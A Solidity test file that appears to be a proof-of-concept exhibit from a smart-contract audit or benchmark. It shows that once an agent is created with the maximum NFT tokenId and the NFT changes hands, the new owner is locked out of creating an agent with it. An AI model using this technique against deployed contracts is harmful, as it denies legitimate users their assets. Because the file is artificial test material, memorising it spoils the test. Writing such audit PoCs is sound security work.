// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract SimpleNFT_434_L09_r1 {
    mapping(uint256 => address) public ownerOf;

    function mint(address to, uint256 id) external {
        ownerOf[id] = to;
    }

    function transferFrom(address from, address to, uint256 id) external {
        require(ownerOf[id] == from, "not owner");
        ownerOf[id] = to;
    }
}

contract Exploit_434_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        SimpleNFT_434_L09_r1 nft = new SimpleNFT_434_L09_r1();
        blueprint.setNFTContractAddress(address(nft));

        address alice = address(0xA11CE1);
        address bob = address(0xB0B);
        address carol = address(0xCA401);

        // Before probe: Carol can legitimately create an agent with edge tokenId 0.
        nft.mint(carol, 0);
        bytes32 pidBefore = bytes32(uint256(1));
        bytes memory dataBefore = _createAgentData(pidBefore, 0);
        vm.prank(carol);
        bool okBefore = _probe("edgeTokenIdLock", address(blueprint), dataBefore);
        assertTrue(okBefore, "before probe failed");

        // Alice creates an agent with max tokenId, then transfers the NFT to Bob.
        uint256 maxId = type(uint256).max;
        nft.mint(alice, maxId);
        bytes32 pidAlice = bytes32(uint256(2));
        vm.prank(alice);
        blueprint.createAgentWithNFT(pidAlice, "base64", address(0), "server", maxId);

        vm.prank(alice);
        nft.transferFrom(alice, bob, maxId);

        // After probe: Bob's fresh legitimate attempt with the same tokenId must revert.
        bytes32 pidBob = bytes32(uint256(3));
        bytes memory dataAfter = _createAgentData(pidBob, maxId);
        vm.prank(bob);
        bool okAfter = _probe("edgeTokenIdLock", address(blueprint), dataAfter);
        assertFalse(okAfter, "locked tokenId unexpectedly usable");
    }

    function _createAgentData(bytes32 pid, uint256 tokenId) private pure returns (bytes memory) {
        return abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid,
            "base64",
            address(0),
            "server",
            tokenId
        );
    }
}
